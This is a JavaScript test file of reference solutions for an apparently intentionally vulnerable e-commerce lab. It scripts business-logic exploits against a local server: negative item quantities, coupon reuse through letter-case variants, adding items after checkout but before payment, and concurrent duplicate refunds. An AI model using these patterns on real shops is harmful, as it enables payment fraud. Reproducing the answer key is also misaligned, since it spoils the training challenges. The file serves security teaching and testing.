// MAINTAINER REFERENCE SOLUTIONS (spoilers)
const test = require('node:test');
const assert = require('node:assert');
const { createApp } = require('../src/server');
const challenges = require('../src/challenges');

const add = (api, productId, qty) => api('/cart/items', { productId, qty });
const buy = async api => { const c = await api('/checkout', {}); await api(`/orders/${c.orderId}/pay`, {}); return c.orderId; };
const solve = {
  'BL-ECOM-001': async api => { await add(api,1,1); await add(api,3,-10); await add(api,3,-10); await buy(api); },
  'BL-ECOM-002': async api => { await add(api,1,1); for (const code of ['SAVE20','save20','Save20','sAve20']) await api('/cart/coupon',{code}); await buy(api); },
  'BL-ECOM-003': async api => { await add(api,3,1); const c = await api('/checkout',{}); await add(api,1,1); await api(`/orders/${c.orderId}/pay`,{}); },
  'BL-ECOM-004': async api => { await add(api,3,1); const id = await buy(api); await Promise.all(Array.from({length:5}, () => api(`/orders/${id}/refund`,{}))); },
};

test('each exploit works only on its own challenge; reset restores', async t => {
  const server = createApp({ limit: 10000 }).listen(0, '127.0.0.1');
  t.after(() => server.close());
  await new Promise(r => server.once('listening', r));
  const root = `http://127.0.0.1:${server.address().port}`;
  const solved = async id => (await (await fetch(`${root}/api/challenges`)).json()).find(c => c.id === id).solved;
  const reset = id => fetch(`${root}/api/challenges/${id}/reset`, { method: 'POST' });
  for (const [exploit, run] of Object.entries(solve)) for (const { id } of challenges.filter(c => /^BL-ECOM/.test(c.id))) {
    await t.test(`${exploit} exploit against ${id}`, async () => {
      await reset(id);
      let token;
      const api = async (p, body) => (await fetch(`${root}/labs/${id}/api${p}`, { method: 'POST',
        headers: { 'content-type': 'application/json', authorization: `Bearer ${token}` }, body: JSON.stringify(body) })).json();
      token = (await api('/login', challenges[0].credentials)).token;
      await run(api);
      assert.strictEqual(await solved(id), id === exploit);
      await reset(id);
      assert.strictEqual(await solved(id), false);
    });
  }
});
